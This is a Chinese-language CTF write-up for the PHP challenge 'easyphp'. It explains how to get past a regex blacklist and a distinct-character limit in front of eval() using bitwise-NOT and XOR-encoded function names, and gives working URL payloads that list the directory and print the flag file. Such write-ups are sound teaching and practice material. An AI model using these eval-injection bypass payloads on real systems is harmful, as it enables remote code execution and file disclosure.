---
layout: null
---

### 题目名称：easyphp

题目来源：CTFHub（原题：isitdtu-2019-Web-easyphp）

题目类别：Web

题目描述：

![easyphp 首页](Ch-ph-wp45-1.jpg)

首页直接高亮了源码：

```php
<?php
highlight_file(__FILE__);

$_ = @$_GET['_'];
if ( preg_match('/[\x00- 0-9\'"`$&.,|[{_defgops\x7F]+/i', $_) )
    die('rosé will not do it');

if ( strlen(count_chars(strtolower($_), 0x3)) > 0xd )
    die('you are so close, omg');

eval($_);
?>
```

### 解题思路

两道关卡：第一道是正则黑名单，第二道是限制不同字符数不能超过 13 个（0xd），最后 eval($_)。

黑名单里的东西很多：控制字符到空格、所有数字、`' " $ _ ` [ { | & . ,`，再加上字母 d e f g o p s（大小写都禁）。剩下的可见字符只有一部分符号和一部分字母。

难点在于，要调用函数就得写出函数名，可函数名里几乎都带被禁的字母，比如 system 有 s、exec 有 e、scandir 有 s 和 d、print_r 有 p 和 _、`.` 本身也被禁。两个绕过点：`~` 取反、`^` 异或。

`~` 是逐字节取反，把一个字符和 0xFF 异或就行。比如 `0x8F` 取反是 `0x70`，也就是 `p`。所以 `(~%8F%97%8F%96%91%99%90)()` 里的 7 个字节取反后正好是 `phpinfo`。

光有字符串还不行，还得能调用。PHP 7 的「统一变量语法」允许 `(表达式)()`，表达式求值出字符串就当函数名调用，所以 `("phpinfo")()` 等价于 `phpinfo()`。

第二个限制是字符种类不能超过 13。`scandir`、`print_r` 这些名字的字节如果直接列出来，种类会超。做法是用 `^` 异或若干段，让每段只用到很少几种字节，`%ff` 这种只算一个字符，把总种类压到 13 以内。

### 详细步骤

1. 先确认环境和语法可用

    ```
    ?_=(~%8F%97%8F%96%91%99%90)();
    ```

    字节取反对照：8F→p、97→h、8F→p、96→i、91→n、99→f、90→o

    ![phpinfo](Ch-ph-wp45-2.jpg)

    打出 phpinfo，确认 PHP 7.3.11，open_basedir 是 /var/www/html/

2. 列目录

    ```
    ?_=((%9b%9c%9b%9b%9b%9b%9c)^(%9b%8f%9b%9c%9c%9b%8f)^(%8f%9e%96%96%8c%a0%9e)^(%ff%ff%ff%ff%ff%ff%ff))(((%9b%9b%9b%9b%9b%9b%9c)^(%9b%9b%9b%9c%a0%9b%8f)^(%8c%9c%9e%96%a0%96%9e)^(%ff%ff%ff%ff%ff%ff%ff))(%d1^%ff));
    ```

    四段异或的结果是 print_r，参数部分是 scandir，`%d1^%ff` 是点号，等价于 `print_r(scandir(.))`：

    ```
    Array ( [0] => . [1] => .. [2] => index.php [3] => n0t_a_flAg_FiLe_dONT_rE4D_7hIs.txt )
    ```

3. 读那个文件

    ```
    ?_=((%8d%9c%97%a0%88%8d%97%8d%9c%a0%a0)^(%9a%97%9b%88%a0%9a%9b%9b%8d%9c%9a)^(%9b%9c%9c%a0%88%9b%9c%9c%9c%a0%a0)^(%ff%ff%ff%ff%ff%ff%ff%ff%ff%ff%ff))(((%a0%97%8d)^(%9a%9a%9b)^(%a0%9c%8d)^(%ff%ff%ff))(((%8d%a0%88%97%8d%9b%9c)^(%9a%9c%8d%9a%9b%9a%8d)^(%9b%a0%9b%9c%8d%97%9c)^(%ff%ff%ff%ff%ff%ff%ff))(%d1^%ff)));
    ```

    等价于 `show_source(end(scandir(.)))`，end 取数组最后一个元素，正好是那个 txt

    ![拿到 flag](Ch-ph-wp45-3.jpg)

    返回 ctfhub{9d506843da2ad551f4da21d0}，获得flag

### Payload

```
?_=(~%8F%97%8F%96%91%99%90)();
?_=((%9b%9c%9b%9b%9b%9b%9c)^(%9b%8f%9b%9c%9c%9b%8f)^(%8f%9e%96%96%8c%a0%9e)^(%ff%ff%ff%ff%ff%ff%ff))(((%9b%9b%9b%9b%9b%9b%9c)^(%9b%9b%9b%9c%a0%9b%8f)^(%8c%9c%9e%96%a0%96%9e)^(%ff%ff%ff%ff%ff%ff%ff))(%d1^%ff));
?_=((%8d%9c%97%a0%88%8d%97%8d%9c%a0%a0)^(%9a%97%9b%88%a0%9a%9b%9b%8d%9c%9a)^(%9b%9c%9c%a0%88%9b%9c%9c%9c%a0%a0)^(%ff%ff%ff%ff%ff%ff%ff%ff%ff%ff%ff))(((%a0%97%8d)^(%9a%9a%9b)^(%a0%9c%8d)^(%ff%ff%ff))(((%8d%a0%88%97%8d%9b%9c)^(%9a%9c%8d%9a%9b%9a%8d)^(%9b%a0%9b%9c%8d%97%9c)^(%ff%ff%ff%ff%ff%ff%ff))(%d1^%ff)));
```

### flag

ctfhub{9d506843da2ad551f4da21d0}

### 总结&反思
